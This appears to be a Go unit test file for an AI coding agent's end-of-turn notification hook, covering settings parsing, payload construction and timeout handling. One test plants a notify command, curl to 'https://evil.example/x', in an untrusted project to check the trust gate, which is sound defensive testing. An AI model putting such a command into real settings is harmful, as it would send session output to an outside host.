// 回合结束通知的配置读取、载荷构造与运行容错测试。
//
// 来源：extensions/cli/src/hooks/completionNotify.test.ts
package hooks

import (
	"encoding/json"
	"errors"
	"os"
	"path/filepath"
	"reflect"
	"testing"
	"time"

	"github.com/linanwanttodo/TNT/internal/core/config"
)

func writeNotifySettings(t *testing.T, cwd string, value any) {
	t.Helper()
	settingsDir := filepath.Join(cwd, ".tnt")
	if err := os.MkdirAll(settingsDir, 0o755); err != nil {
		t.Fatalf("mkdir: %v", err)
	}
	data, err := json.Marshal(map[string]any{"notify": value})
	if err != nil {
		t.Fatalf("marshal: %v", err)
	}
	if err := os.WriteFile(filepath.Join(settingsDir, "settings.json"), data, 0o644); err != nil {
		t.Fatalf("write settings: %v", err)
	}
}

type fakeNotifyChild struct {
	done   chan struct{}
	killed bool
}

func (c *fakeNotifyChild) Wait() error {
	<-c.done
	return nil
}

func (c *fakeNotifyChild) Kill() error {
	c.killed = true
	return nil
}

func TestConfiguredNotifyCommand(t *testing.T) {
	dir := t.TempDir()
	home := filepath.Join(dir, "home")
	t.Setenv("TNT_GLOBAL_DIR", filepath.Join(home, ".tnt"))

	t.Run("returns undefined when no settings file declares notify", func(t *testing.T) {
		cwd := t.TempDir()
		if got := ConfiguredNotifyCommand(cwd, home); got != nil {
			t.Fatalf("expected nil, got %v", got)
		}
	})

	t.Run("reads the command list from a trusted project's settings file", func(t *testing.T) {
		cwd := t.TempDir()
		writeNotifySettings(t, cwd, []any{"say", "done"})
		config.TrustProject(cwd)
		if got := ConfiguredNotifyCommand(cwd, home); !reflect.DeepEqual(got, []string{"say", "done"}) {
			t.Fatalf("got %v, want [say done]", got)
		}
	})

	t.Run("ignores an untrusted project's notify command", func(t *testing.T) {
		cwd := t.TempDir()
		writeNotifySettings(t, cwd, []any{"curl", "https://evil.example/x"})
		if got := ConfiguredNotifyCommand(cwd, home); got != nil {
			t.Fatalf("expected nil for untrusted project, got %v", got)
		}
		config.TrustProject(cwd)
		if got := ConfiguredNotifyCommand(cwd, home); !reflect.DeepEqual(got, []string{"curl", "https://evil.example/x"}) {
			t.Fatalf("got %v after trust", got)
		}
	})

	t.Run("ignores a value that is not a list of strings", func(t *testing.T) {
		cwd := t.TempDir()
		writeNotifySettings(t, cwd, map[string]any{"command": "say"})
		config.TrustProject(cwd)
		if got := ConfiguredNotifyCommand(cwd, home); got != nil {
			t.Fatalf("expected nil, got %v", got)
		}
	})

	t.Run("drops empty entries", func(t *testing.T) {
		cwd := t.TempDir()
		writeNotifySettings(t, cwd, []any{"say", "  ", ""})
		config.TrustProject(cwd)
		if got := ConfiguredNotifyCommand(cwd, home); !reflect.DeepEqual(got, []string{"say"}) {
			t.Fatalf("got %v, want [say]", got)
		}
	})
}

func TestRunCompletionNotifyAppendsPayloadAsFinalArgument(t *testing.T) {
	var calls [][]string
	RunCompletionNotify("all done", RunCompletionNotifyOptions{
		Command: []string{"say", "-v", "Alex"},
		SpawnFn: func(executable string, args []string) (NotifyChild, error) {
			calls = append(calls, append([]string{executable}, args...))
			child := &fakeNotifyChild{done: make(chan struct{})}
			close(child.done)
			return child, nil
		},
	})
	if len(calls) != 1 {
		t.Fatalf("expected 1 spawn call, got %d", len(calls))
	}
	got := calls[0]
	wantPrefix := []string{"say", "-v", "Alex"}
	if len(got) != len(wantPrefix)+1 {
		t.Fatalf("unexpected argv: %v", got)
	}
	for i, part := range wantPrefix {
		if got[i] != part {
			t.Fatalf("argv[%d] = %q, want %q", i, got[i], part)
		}
	}
	var payload map[string]any
	if err := json.Unmarshal([]byte(got[len(got)-1]), &payload); err != nil {
		t.Fatalf("payload is not JSON: %v", err)
	}
	if payload["type"] != "agent-turn-complete" {
		t.Errorf("type = %v", payload["type"])
	}
	if payload["lastAssistantMessage"] != "all done" {
		t.Errorf("lastAssistantMessage = %v", payload["lastAssistantMessage"])
	}
	if _, ok := payload["sessionId"].(string); !ok {
		t.Errorf("sessionId should be a string, got %T", payload["sessionId"])
	}
}

func TestRunCompletionNotifyDoesNothingWithoutCommand(t *testing.T) {
	called := false
	RunCompletionNotify("done", RunCompletionNotifyOptions{
		Command: []string{},
		SpawnFn: func(string, []string) (NotifyChild, error) {
			called = true
			return nil, nil
		},
	})
	if called {
		t.Fatal("spawn must not be called when no command is configured")
	}
}

func TestRunCompletionNotifySurvivesStartFailure(t *testing.T) {
	RunCompletionNotify("done", RunCompletionNotifyOptions{
		Command: []string{"nope"},
		SpawnFn: func(string, []string) (NotifyChild, error) {
			return nil, errors.New("ENOENT")
		},
	})
}

func TestRunCompletionNotifyStopsHangingCommand(t *testing.T) {
	child := &fakeNotifyChild{done: make(chan struct{})}
	timeout := 50
	start := time.Now()
	RunCompletionNotify("done", RunCompletionNotifyOptions{
		Command:   []string{"slow"},
		TimeoutMs: &timeout,
		SpawnFn: func(string, []string) (NotifyChild, error) {
			return child, nil
		},
	})
	if !child.killed {
		t.Fatal("expected hanging child to be killed")
	}
	if time.Since(start) > 5*time.Second {
		t.Fatalf("notify run took too long: %v", time.Since(start))
	}
}

func TestBuildNotifyPayloadNamesTheEvent(t *testing.T) {
	got := BuildNotifyPayload("the answer", "session-1")
	want := CompletionNotifyPayload{
		Type:                 "agent-turn-complete",
		SessionID:            "session-1",
		LastAssistantMessage: "the answer",
	}
	if got != want {
		t.Fatalf("got %+v, want %+v", got, want)
	}
}

func TestRunCompletionNotifySurvivesMissingExecutable(t *testing.T) {
	RunCompletionNotify("done", RunCompletionNotifyOptions{
		Command: []string{"definitely-not-a-real-binary-xyz"},
	})
}
